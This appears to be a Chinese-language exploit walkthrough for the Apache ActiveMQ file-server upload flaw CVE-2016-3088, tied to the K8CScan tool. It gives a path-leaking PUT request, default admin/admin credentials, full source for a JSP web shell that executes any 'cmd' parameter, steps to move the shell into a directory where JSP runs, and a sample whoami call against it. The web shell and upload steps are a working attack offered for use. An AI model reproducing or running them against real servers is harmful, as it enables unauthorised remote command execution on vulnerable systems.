## ActiveMQ GetShell CVE-2016-3088

### 0x000 漏洞信息
漏洞编号: CVE-2016-3088<br>
漏洞原理: ActiveMQ 中的 FileServer 服务允许用户通过 PUT/MOVE方法上传文件到指定目录<br>
影响版本: Apache ActiveMQ 5.0.0 – 5.13.2<br>
### 0x001 获取路径
PUT /fileserver/%20/%20<br>
![](https://github.com/k8gege/K8CScan/blob/master/ExpGenerator/Demo/ActiveMQGetShell1.PNG)
### 0x002 上传shell
上传文件和移动文件均需登陆,默认帐密admin/admin<br>
<br>
<%@ page import="java.io.*"%><br>
<%<br>
    out.print("Hello</br>");<br>
    String strcmd = request.getParameter("cmd");<br>
    String line =null;<br>
    Process p=Runtime.getRuntime().exec(strcmd);<br>
     InputStream is = p.getInputStream();<br>
      BufferedReader br = new BufferedReader(new InputStreamReader(is));<br>
    while((line =br.readLine())!=null){<br>
        out.print(line+"<br>");<br>
    }<br>
%><br>

![](https://github.com/k8gege/K8CScan/blob/master/ExpGenerator/Demo/ActiveMQGetShell2.PNG)
### 0x003 移动shell
根目录和fileserver均不解析JSP文件,好在admin和api目录可以解析<br>
![](https://github.com/k8gege/K8CScan/blob/master/ExpGenerator/Demo/ActiveMQGetShell3.PNG)
### 0x004 Cscan调用
![](https://github.com/k8gege/K8CScan/blob/master/ExpGenerator/Demo/ActiveMQGetShell4.PNG)
### 0x005 连接shell
访问http://192.168.1.26:8161/admin/shell.jsp?cmd=whoami<br>
![](https://github.com/k8gege/K8CScan/blob/master/ExpGenerator/Demo/ActiveMQGetShell5.PNG)

### 0x006 视频教程
[https://github.com/k8gege/K8CScan/blob/master/Video/K8Cscan Apache ActiveMQ GetShell CVE-2016-3088.rar](https://github.com/k8gege/K8CScan/blob/master/Video/K8Cscan%20Apache%20ActiveMQ%20GetShell%20CVE-2016-3088.rar)